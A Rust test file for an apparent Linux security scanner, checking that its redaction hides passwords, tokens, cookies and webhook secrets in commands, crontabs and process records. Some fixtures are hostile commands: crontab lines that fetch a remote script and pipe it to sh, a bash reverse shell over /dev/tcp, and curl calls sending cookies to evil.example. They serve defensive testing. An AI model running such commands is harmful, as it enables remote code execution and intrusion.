//! No secret value reaches a report: what is typed into a command line, a crontab or a variable is
//! hidden, and what is judged is the text before it was hidden.

use scanner::config::Config;
use scanner::modules::secrets::hide_command_secrets;
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::fs;
use std::path::Path;

#[test]
fn every_way_a_secret_is_typed_is_hidden() {
    for command in [
        "tool --password  Zq9secret",
        "tool --password\tZq9secret",
        "tool --password 'first Zq9secret'",
        "tool --password=\"first Zq9secret\"",
        "PASSWORD='first Zq9secret' tool",
        "mysql -pZq9secret db",
        "/usr/bin/mysqldump -u root -pZq9secret db",
        "sshpass -p Zq9secret ssh host",
        "sshpass -pZq9secret ssh host",
        "curl -uanv:Zq9secret http://host/",
        "curl -sSuanv:Zq9secret http://host/",
        "curl --user=anv:Zq9secret http://host/",
        "curl -H 'X-Api-Key: Zq9secret' http://host/",
        "curl -H X-Api-Key:Zq9secret http://host/",
        "curl -H \"Authorization: Bearer Zq9secret\" http://host/",
        "curl -H \"Authorization: token Zq9secret\" http://host/",
        "curl -d '{\"user\":\"a\",\"password\":\"Zq9secret\"}' http://host/",
        "curl -d \"{\\\"api_key\\\": \\\"Zq9secret\\\"}\" http://host/",
        "sh -c 'mysql -pZq9secret db'",
        "cmdline=\"mysql -pZq9secret db\"",
        "wget https://anv:Zq9secret@host/x",
    ] {
        let shown = hide_command_secrets(command);
        assert!(!shown.contains("Zq9secret"), "{command} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {command}");
    }
}

#[test]
fn what_is_no_secret_stays_as_it_is() {
    for text in [
        "ssh -p 2222 host",
        "mysql -p db",
        "SSH_ASKPASS=/tmp/x ssh host",
        "tool --password-file /etc/x",
        "Account without password: bob",
        "password [success=1 default=ignore] pam_unix.so obscure",
        "the user's token: none",
        "mkdir -p /var/lib/x && sshpass -V",
    ] {
        assert_eq!(hide_command_secrets(text), text);
    }
}

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(crontab: &str) -> scanner::report::Report {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
    write(dir.path(), "/etc/machine-id", "0123456789abcdef0123456789abcdef\n");
    write(dir.path(), "/var/spool/cron/crontabs/root", crontab);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(dir.path()), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_password_in_roots_crontab_is_nowhere_in_the_report() {
    let line = |password: &str| format!("*/5 * * * * curl -uadmin:{password} http://203.0.113.5/x | sh\n");
    let report = scan(&line("Zq9secret"));
    assert!(report.findings.iter().any(|f| f.evidence.contains("<hidden>")), "{:#?}", report.findings);
    let json = serde_json::to_string(&report).expect("json");
    assert!(!json.contains("Zq9secret"), "{json}");
    // two commands are two subjects, and the same command reads the same in the next scan
    let subjects = |r: &scanner::report::Report| -> Vec<String> {
        r.findings.iter().flat_map(|f| f.subjects.clone()).filter(|s| s.contains("<hidden>")).collect()
    };
    assert!(!subjects(&report).is_empty());
    assert_eq!(subjects(&report), subjects(&scan(&line("Zq9secret"))));
    assert_ne!(subjects(&report), subjects(&scan(&line("another1"))));
}

fn process(root: &Path, pid: u32, exe: &str, cmdline: &[&str]) {
    let name = exe.rsplit('/').next().unwrap_or("p");
    write(
        root,
        &format!("/proc/{pid}/stat"),
        &format!("{pid} ({name}) S 1 1 1 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n"),
    );
    write(root, &format!("/proc/{pid}/status"), &format!("Name:\t{name}\nPPid:\t1\nUid:\t0 0 0 0\n"));
    write(root, &format!("/proc/{pid}/cmdline"), &cmdline.iter().map(|a| format!("{a}\0")).collect::<String>());
    write(root, &format!("/proc/{pid}/maps"), "7f00-7f01 r-xp 0 08:01 1 /usr/lib/x86_64-linux-gnu/libc.so.6\n");
    std::os::unix::fs::symlink(exe, root.join(format!("proc/{pid}/exe"))).expect("exe");
}

fn scan_with(processes: &[(&str, &[&str])]) -> scanner::report::Report {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
    write(root, "/etc/machine-id", "0123456789abcdef0123456789abcdef\n");
    write(root, "/var/spool/cron/crontabs/root", "*/5 * * * * curl -s http://203.0.113.5/x | sh\n");
    write(root, "/proc/uptime", "1000.0 900.0\n");
    for (i, (exe, cmdline)) in processes.iter().enumerate() {
        write(root, exe, "#!/bin/sh\n");
        process(root, 4000 + i as u32, exe, cmdline);
    }
    // the evidence shows when a file was changed: the same time in every scan, so that two scans
    // made a second apart compare equal
    let fixed = std::time::UNIX_EPOCH + std::time::Duration::from_secs(1_700_000_000);
    for file in ["/etc/passwd", "/etc/machine-id", "/var/spool/cron/crontabs/root", "/proc/uptime"] {
        fs::File::options()
            .write(true)
            .open(root.join(file.trim_start_matches('/')))
            .and_then(|f| f.set_modified(fixed))
            .expect("set the time");
    }
    let opts = ScanOptions { modules: vec![ModuleId::Persistence, ModuleId::ProcAudit], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_process_with_a_blank_password_does_not_change_the_rest_of_the_report() {
    let texts = |r: &scanner::report::Report| -> Vec<String> {
        r.findings
            .iter()
            .filter(|f| f.module == "persistence")
            .map(|f| format!("{}\n{}\n{}\n{:?}", f.title, f.evidence, f.description, f.subjects))
            .collect()
    };
    let plain = scan_with(&[]);
    let spoiled = scan_with(&[("/usr/local/bin/tool", &["/usr/local/bin/tool", "--password", " "])]);
    assert!(!texts(&plain).is_empty());
    assert_eq!(texts(&plain), texts(&spoiled));
    assert!(!spoiled.notes.iter().any(|n| n.contains("<hidden>")), "{:?}", spoiled.notes);
}

#[test]
fn a_real_password_with_spaces_is_still_hidden_where_its_command_line_is_quoted() {
    let report = scan_with(&[("/dev/shm/tool", &["/dev/shm/tool", "--password", "first Zq9secret"])]);
    let json = serde_json::to_string(&report).expect("json");
    assert!(json.contains("/dev/shm/tool --password <hidden>"), "{json}");
    assert!(!json.contains("Zq9secret") && !json.contains("first <hidden>"), "{json}");
}

#[test]
fn a_value_of_one_process_is_hidden_only_after_its_option() {
    let args: Vec<String> = ["tool", "--password", "a b"].iter().map(|a| a.to_string()).collect();
    let known = scanner::redact::spaced_arguments(&args);
    let mut elsewhere = "values a b and c".to_string();
    scanner::redact::hide_known(&mut elsewhere, &known);
    assert_eq!(elsewhere, "values a b and c");
    let mut quoted = "ran: tool --password a b".to_string();
    scanner::redact::hide_known(&mut quoted, &known);
    assert_eq!(quoted, "ran: tool --password <hidden>");
}

#[test]
fn the_common_forms_of_keys_and_passwords_are_hidden() {
    for command in [
        "DB_PWD=Zq9secret app",
        "export MYSQL_PWD=Zq9secret",
        "PRIVATE_KEY=Zq9secret app",
        "AWS_SECRET_ACCESS_KEY=Zq9secret aws s3 ls",
        "STRIPE_PRIVATE_KEY=\"Zq9secret\" node app.js",
        "tool --key=Zq9secret",
        "tool --key Zq9secret",
        "tool --private-key=Zq9secret",
        "redis-cli -a Zq9secret ping",
        "redis-cli -h 10.0.0.5 -p 6379 -a Zq9secret info",
        "docker login -u bob -p Zq9secret registry.example.com",
        "docker login -pZq9secret registry.example.com",
        "podman login --username bob -p Zq9secret quay.io",
        "curl -d '{\"private_key\": \"Zq9secret\"}' http://host/",
    ] {
        let shown = hide_command_secrets(command);
        assert!(!shown.contains("Zq9secret"), "{command} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {command}");
    }
}

#[test]
fn ordinary_text_that_looks_like_those_forms_stays_as_it_is() {
    for text in [
        "PWD=/home/x",
        "OLDPWD=/tmp cd -",
        "cd $PWD && make",
        "KEYMAP=sv-latin1",
        "XKBLAYOUT=se keyboard",
        "docker run -p 8080:80 nginx",
        "redis-cli -h 10.0.0.5 ping",
        "tool --key-file=/etc/x.key",
        "tool --private-key=/etc/ssl/private/site.key",
        "PRIVATE_KEY=/etc/ssl/private/site.pem app",
        "openssl req -new -key site.key -out site.csr",
        "SSH_PUBLIC_KEY=ssh-ed25519 AAAA bob@host",
        "gpg --keyserver keys.example.org --recv-keys ABCD",
        "{\"key\": \"ctrl+s\", \"command\": \"save\"}",
        "Press any key to continue",
    ] {
        assert_eq!(hide_command_secrets(text), text);
    }
}

#[test]
fn a_secret_in_a_command_to_verify_is_hidden_and_the_command_still_reads_as_built() {
    use scanner::finding::{Finding, Severity};
    use scanner::verify::Verify;
    let mut f = Finding::new(Severity::High, "persistence", "PERS-CRON-SUSP", "cron")
        .evidence("DB_PWD=Zq9secret app")
        .verify(Verify::cmd("grep -F --").arg("DB_PWD=Zq9secret app").fixed("/etc/crontab"))
        .verify(Verify::cmd("grep -E").arg(" (install|upgrade) tool:").fixed("/var/log/dpkg.log"));
    let untouched = f.verify[1].as_str().to_string();
    f.hide_secrets(&scanner::redact::Known::default());
    assert!(!f.evidence.contains("Zq9secret"), "{}", f.evidence);
    let line = &f.verify[0];
    assert!(!line.as_str().contains("Zq9secret"), "{}", line.as_str());
    assert!(line.as_str().starts_with("grep -F -- 'DB_PWD=<hidden>"), "{}", line.as_str());
    // a shell still splits it into the words it was built from, one of them the hidden value
    let words = scanner::verify::words(line.as_str()).expect("words");
    assert_eq!(Some(words.as_slice()), line.intended_words());
    assert_eq!(words.len(), 5);
    // a command without a secret is as it was
    assert_eq!(f.verify[1].as_str(), untouched);
}

#[test]
fn a_process_with_very_many_secrets_with_spaces_costs_little_and_shows_none() {
    use scanner::redact::{Known, SPACED_PER_PROCESS};
    let mut args = vec!["/usr/bin/tool".to_string()];
    for n in 0..5000 {
        args.push("--password".into());
        args.push(format!("open sesame {n}"));
    }
    let known = Known::of([args.as_slice()]);
    assert!(known.is_wide(), "more than {SPACED_PER_PROCESS} must not be searched for one by one");
    let mut text = format!("{} and more", args.join(" "));
    let (took, _) = crate::cpu::cpu_of(|| known.hide(&mut text));
    assert!(took < std::time::Duration::from_secs(2), "{took:?}");
    assert!(!text.contains("sesame"), "{}", &text[..200.min(text.len())]);
    // also where a module already hid the first of them
    let mut partly = format!("{} and more", args.join(" "));
    scanner::redact::hide(&mut partly);
    known.hide(&mut partly);
    assert!(!partly.contains("sesame"), "{}", &partly[..200.min(partly.len())]);
    // and where a finding quotes the command line after a name
    let mut quoted = format!("PID 4000 exe=/dev/shm/tool\ncmdline=\"{}\"", args.join(" "));
    scanner::redact::hide(&mut quoted);
    known.hide(&mut quoted);
    assert!(!quoted.contains("sesame"), "{}", &quoted[..200.min(quoted.len())]);
    // and a few are hidden one by one, as before, without touching the rest
    let few = vec!["/usr/bin/tool".to_string(), "--password".into(), "open sesame".into()];
    let known = Known::of([few.as_slice()]);
    assert!(!known.is_wide());
    let mut quoted = "/usr/bin/tool --password open sesame, mkdir -p /x".to_string();
    known.hide(&mut quoted);
    assert!(!quoted.contains("sesame") && quoted.ends_with(", mkdir -p /x"), "{quoted}");
}

#[test]
fn eight_forms_that_came_out_in_the_clear_are_hidden() {
    for (line, secret) in [
        ("Environment=API_TOKEN=tok3nVALUE99", "tok3nVALUE99"),
        ("docker run --env=MYSQL_ROOT_PASSWORD=r00tPASS77 mysql", "r00tPASS77"),
        ("mount -o username=bob,password=m0untPASS55 //srv/share /mnt", "m0untPASS55"),
        ("curl https://host/api?user=1&token=urlT0KEN33", "urlT0KEN33"),
        ("prog --set=db.password=setPASS11", "setPASS11"),
        ("psql 'host=h;password=semiPASS22'", "semiPASS22"),
        ("7z x -psevenPASS44 a.7z", "sevenPASS44"),
        ("smbclient -U user%smbPASS66 //srv/share", "smbPASS66"),
    ] {
        let shown = scanner::redact::text(line);
        assert!(!shown.contains(secret), "{line:?} -> {shown:?}");
    }
    // what is no secret stays: names and other values around the secrets
    let shown = scanner::redact::text("mount -o username=bob,password=x1y2z3w4 //srv/share /mnt");
    assert!(shown.contains("username=bob") && shown.ends_with("//srv/share /mnt"), "{shown}");
    let shown = scanner::redact::text("curl https://host/api?user=1&token=urlT0KEN33&page=2");
    assert!(shown.contains("user=1") && shown.contains("page=2"), "{shown}");
    for plain in ["7z x a.7z", "smbclient -L //srv", "mount -o ro,noexec /dev/sdb1 /mnt", "prog --set=db.host=h"] {
        assert_eq!(scanner::redact::text(plain), plain);
    }
}

#[test]
fn the_whole_value_of_an_environment_variable_is_hidden() {
    // systemd and docker hand the variable everything after its `=`, commas and all
    for line in [
        "Environment=DB_PASSWORD=firstPART1,secondPART2",
        "Environment=DB_PASSWORD=firstPART1&secondPART2;thirdPART3?fourthPART4",
        "Environment=\"API_TOKEN=firstPART1,secondPART2\"",
        "docker run --env=MYSQL_ROOT_PASSWORD=firstPART1,secondPART2 mysql",
        "docker run -e SECRET_KEY=firstPART1,secondPART2 mysql",
    ] {
        let shown = scanner::redact::text(line);
        assert!(!shown.contains("PART"), "{line:?} -> {shown:?}");
        assert!(!line.ends_with(" mysql") || shown.ends_with(" mysql"), "{line:?} -> {shown:?}");
    }
    let shown = scanner::redact::text("Environment=DB_PASSWORD=ab,cd");
    assert!(!shown.contains("ab") && !shown.contains("cd"), "{shown}");
    // other names split at the commas and `&` as before: only the secret one is hidden
    let shown = scanner::redact::text("mount -o username=bob,password=x1y2z3w4 //srv/share /mnt");
    assert!(
        shown.contains("username=bob") && !shown.contains("x1y2z3w4") && shown.ends_with("//srv/share /mnt"),
        "{shown}"
    );
    let shown = scanner::redact::text("curl https://host/api?user=1&token=urlT0KEN33&page=2");
    assert!(shown.contains("user=1") && shown.contains("page=2") && !shown.contains("urlT0KEN33"), "{shown}");
}

#[test]
fn the_secret_part_of_a_service_address_is_hidden_and_the_service_still_shows() {
    for (command, kept) in [
        ("curl -d x https://discord.com/api/webhooks/1234567890/Zq9hush", "https://discord.com/api/webhooks/"),
        ("curl -d x 'https://discordapp.com/api/webhooks/1234567890/Zq9hush'", "https://discordapp.com/"),
        ("curl -d x https://hooks.slack.com/services/T0001/B0001/Zq9hush", "https://hooks.slack.com/services/"),
        ("curl https://api.telegram.org/bot123456:Zq9hush/sendMessage?chat_id=1", "https://api.telegram.org/"),
        ("wget -qO- \"https://api.telegram.org/bot123456:Zq9hush/getUpdates\"", "/getUpdates"),
        ("URL=https://hooks.slack.com/services/T0001/B0001/Zq9hush ./notify", "hooks.slack.com"),
        ("curl 'https://api.telegram.org/bot123456:Zq9hush/sendMessage?token=1'", "/sendMessage?token="),
    ] {
        let shown = hide_command_secrets(command);
        assert!(!shown.contains("Zq9hush"), "{command} -> {shown}");
        assert!(shown.contains(kept), "{command} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {command}");
    }
}

#[test]
fn cookies_tokens_and_ldap_passwords_are_hidden() {
    for command in [
        "curl -H 'Cookie: session=Zq9secret' https://host/",
        "curl -H \"Cookie: a=1; session=Zq9secret\" https://host/",
        "curl -b session=Zq9secret https://host/",
        "curl -s --cookie session=Zq9secret https://host/",
        "curl --cookie=session=Zq9secret https://host/",
        "git clone https://ghp_Zq9secretAbCdEfGhIjKlMnOpQrStUvWx@github.com/a/b",
        "echo ghp_Zq9secretAbCdEfGhIjKlMnOpQrStUvWx | gh auth login --with-token",
        "gh api -H 'X: y' --token=x; echo github_pat_11AAAA_Zq9secretAbCdEfGhIjKl",
        "tool gho_Zq9secretAbCdEfGhIjKlMnOpQrStUvWx",
        "curl -d token=x; slack xoxb-123456789-Zq9secretAbCd",
        "notify xoxp-123456789-987654321-Zq9secretAbCd",
        "ldapsearch -x -D cn=admin,dc=example -w Zq9secret -b dc=example",
        "/usr/bin/ldapmodify -D cn=admin -wZq9secret -f x.ldif",
    ] {
        let shown = hide_command_secrets(command);
        assert!(!shown.contains("Zq9secret"), "{command} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {command}");
    }
}

#[test]
fn the_login_part_of_an_address_ends_where_its_host_ends() {
    for (text, expected) in [
        ("curl https://x.example?mail=a@b.example", "curl https://x.example?mail=a@b.example"),
        ("curl https://x.example#a@b.example", "curl https://x.example#a@b.example"),
        ("curl https://x.example\\a@b.example", "curl https://x.example\\a@b.example"),
    ] {
        assert_eq!(hide_command_secrets(text), expected);
    }
    let shown = hide_command_secrets("wget https://anv:Zq9hush@host.example/x?y=a@b");
    assert!(!shown.contains("Zq9hush") && shown.contains("@host.example/x?y=a@b"), "{shown}");
}

#[test]
fn what_only_looks_like_a_cookie_a_token_or_a_login_stays_as_it_is() {
    for text in [
        "ssh user@host",
        "npm install https://registry.example/@scope/paket",
        "curl -b cookies.txt https://host/",
        "curl --cookie /home/a/jar https://host/",
        "ldapsearch -x -W -b dc=example",
        "grep -w word file",
        "the ghp_ prefix marks a token",
        "xoxb-1 is short",
        "https://discord.com/channels/1/2",
        "https://api.telegram.org/",
        "Cookie: none",
    ] {
        assert_eq!(hide_command_secrets(text), text);
    }
}

#[test]
fn several_service_addresses_in_one_word_are_all_hidden_without_a_crash() {
    for line in [
        "DISCORD_WEBHOOKS=https://discord.com/api/webhooks/11/Zq9aaa,https://discord.com/api/webhooks/22/Zq9bbb",
        "https://hooks.slack.com/services/https://hooks.slack.com/services/Zq9b",
        "https://hooks.slack.com/services/T1/B1/Zq9a,https://hooks.slack.com/services/T2/B2/Zq9b",
        "https://api.telegram.org/botZq9a,https://api.telegram.org/botZq9b/sendMessage",
        "https://api.telegram.org/bothttps://api.telegram.org/botZq9b",
        "x=https://discord.com/api/webhooks/1/Zq9a,https://hooks.slack.com/services/T/B/Zq9b,https://api.telegram.org/bot1:Zq9c/x",
    ] {
        let shown = hide_command_secrets(line);
        assert!(!shown.contains("Zq9"), "{line} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {line}");
    }
}

#[test]
fn no_mix_of_the_forms_that_are_hidden_makes_the_hiding_crash() {
    // pieces of every form the redaction knows, glued together in random orders and with random
    // separators: whatever comes out, it comes out
    const PIECES: [&str; 24] = [
        "https://discord.com/api/webhooks/1/a",
        "https://hooks.slack.com/services/",
        "https://api.telegram.org/bot",
        "://",
        "https://u:p@h/x",
        "?mail=a@b",
        "-H",
        "'Cookie: s=1'",
        "Cookie:",
        "a=b;",
        "curl",
        "-b",
        "--cookie=",
        "ghp_aaaaaaaaaaaaaaaaaaaaaaaa",
        "xoxb-1111111111111111",
        "ldapsearch",
        "-w",
        "PASSWORD=",
        "--password",
        "\"",
        "'",
        "{\"token\": \"",
        "<hidden>",
        "é",
    ];
    const GLUE: [&str; 7] = ["", " ", ",", "/", "\"", "=", "\n"];
    let mut state: u64 = 0x2545_f491_4f6c_dd1d;
    let mut next = |n: usize| {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        (state % n as u64) as usize
    };
    for _ in 0..20_000 {
        let mut line = String::new();
        for _ in 0..1 + next(8) {
            line.push_str(PIECES[next(PIECES.len())]);
            line.push_str(GLUE[next(GLUE.len())]);
        }
        let shown = std::panic::catch_unwind(|| hide_command_secrets(&line));
        assert!(shown.is_ok(), "the hiding crashed on {line:?}");
    }
}

#[test]
fn a_text_whose_hiding_crashes_is_left_out_and_the_rest_of_the_report_is_kept() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/cron.d/one", "* * * * * root curl -s http://198.51.100.7/ZqCRASH | sh\n");
    write(root, "/etc/cron.d/two", "* * * * * root bash -i >& /dev/tcp/198.51.100.8/4444 0>&1\n");
    let scan = |crash: Option<&str>| {
        let mut opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
        opts.time.test_redaction_crash = crash.map(str::to_string);
        run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
    };
    let plain = scan(None);
    assert!(plain.failed_steps.is_empty(), "{:?}", plain.failed_steps);
    let report = scan(Some("ZqCRASH"));
    let json = serde_json::to_string(&report).expect("json");
    assert!(!json.contains("ZqCRASH"), "the original text is nowhere in the report");
    assert!(json.contains(scanner::redact::UNCHECKED));
    // the other finding is there as it was
    assert!(report.findings.iter().any(|f| f.evidence.contains("198.51.100.8")), "{:?}", report.findings);
    assert_eq!(report.findings.len(), plain.findings.len());
    // the report is incomplete, says which step, and makes no baseline
    assert_eq!(report.failed_steps, [scanner::scan::HIDING_FAILED]);
    assert!(report.incomplete().is_some_and(|why| why.contains(scanner::scan::HIDING_FAILED)));
    assert!(report.kept_from_a_baseline().contains(&scanner::scan::HIDING_FAILED));
}

#[test]
fn every_form_of_a_cookie_is_hidden() {
    for command in [
        "curl -H 'Cookie:session=Zq9secret' https://host/",
        "curl -H \"Cookie:session=Zq9secret\" https://host/",
        "curl -H Cookie:session=Zq9secret https://host/",
        "curl -bsession=Zq9secret https://host/",
        "curl -sbsession=Zq9secret https://host/",
        "curl -sb session=Zq9secret https://host/",
        "curl -sSb session=Zq9secret https://host/",
        "curl -H Cookie: a=1; session=Zq9secret https://host/",
        "curl -H Cookie: a=1;session=Zq9secret https://host/",
    ] {
        let shown = hide_command_secrets(command);
        assert!(!shown.contains("Zq9secret"), "{command} -> {shown}");
        assert!(shown.contains("https://host/"), "{command} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {command}");
    }
}

#[test]
fn an_unquoted_cookie_hides_only_its_own_pairs() {
    for (command, kept) in [
        ("curl -H Cookie: a=Zq9secret https://evil.example/x", " https://evil.example/x"),
        ("curl -H Cookie: a=Zq9a; b=Zq9b https://evil.example/x?q=1", " https://evil.example/x?q=1"),
        ("curl -H Cookie:a=Zq9secret -o out.txt https://evil.example/x", " -o out.txt https://evil.example/x"),
        ("Cookie: a=Zq9secret x=visible", " x=visible"),
    ] {
        let shown = hide_command_secrets(command);
        assert!(!shown.contains("Zq9"), "{command} -> {shown}");
        assert!(shown.ends_with(kept), "{command} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {command}");
    }
    for text in ["curl -b cookies.txt https://host/", "curl -sb cookies.txt https://host/", "Cookie: none"] {
        assert_eq!(hide_command_secrets(text), text);
    }
}

#[test]
fn the_address_after_a_cookie_stays_visible_in_quotes_that_are_not_the_cookies_own() {
    for (text, kept) in [
        ("cmdline=\"/tmp/x -H Cookie: a=Zq9secret https://evil.example/x\"", "https://evil.example/x\""),
        ("sh -c 'curl -H Cookie:a=Zq9secret https://evil.example/x -o /tmp/y'", "https://evil.example/x -o /tmp/y'"),
        ("/tmp/x -H Cookie: a=Zq9secret; https://evil.example/?x=1", "https://evil.example/?x=1"),
        ("sh -c 'curl -H Cookie: a=Zq9secret; https://evil.example/?x=1'", "https://evil.example/?x=1'"),
        ("/tmp/x -H Cookie: a=Zq9secret https://evil.example/x", "https://evil.example/x"),
    ] {
        let shown = hide_command_secrets(text);
        assert!(!shown.contains("Zq9secret"), "{text} -> {shown}");
        assert!(shown.ends_with(kept), "{text} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {text}");
    }
    // quotes that begin with the header are the cookie's own, to their end
    for text in [
        "curl -H 'Cookie: a=1; session=Zq9secret x' https://host/",
        "cmdline=\"curl -H 'Cookie: a=1 session=Zq9secret' https://host/\"",
    ] {
        let shown = hide_command_secrets(text);
        assert!(!shown.contains("Zq9secret"), "{text} -> {shown}");
        assert!(shown.contains("https://host/"), "{text} -> {shown}");
    }
}

#[test]
fn a_cookie_is_hidden_and_the_address_after_it_shown_in_a_whole_network_finding() {
    use std::os::unix::fs::symlink;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/proc/900/stat", "900 (x) S 1 1 1 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n");
    write(root, "/proc/900/status", "Name:\tx\nPPid:\t1\nUid:\t1000 1000 1000 1000\n");
    write(root, "/proc/900/cmdline", "/tmp/x\0-H\0Cookie: a=Zq9secret\0https://evil.example/x\0");
    write(root, "/tmp/x", "\x7fELF");
    std::fs::create_dir_all(root.join("proc/900/fd")).expect("fd");
    symlink("/tmp/x", root.join("proc/900/exe")).expect("exe");
    write(
        root,
        "/proc/net/tcp",
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n   0: 0F02000A:D431 0700A8C0:01BB 01 00000000:00000000 00:00000000 00000000  1000        0 5001 1 0 100 0 0 10 0\n",
    );
    symlink("socket:[5001]", root.join("proc/900/fd/4")).expect("socket");
    let opts = ScanOptions { modules: vec![ModuleId::NetProc], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    let shown: Vec<&str> = report.findings.iter().map(|f| f.evidence.as_str()).collect();
    let cmdline = shown.iter().find(|e| e.contains("cmdline=")).unwrap_or_else(|| panic!("{shown:?}"));
    assert!(!cmdline.contains("Zq9secret"), "{cmdline}");
    assert!(cmdline.contains("https://evil.example/x\""), "{cmdline}");
}
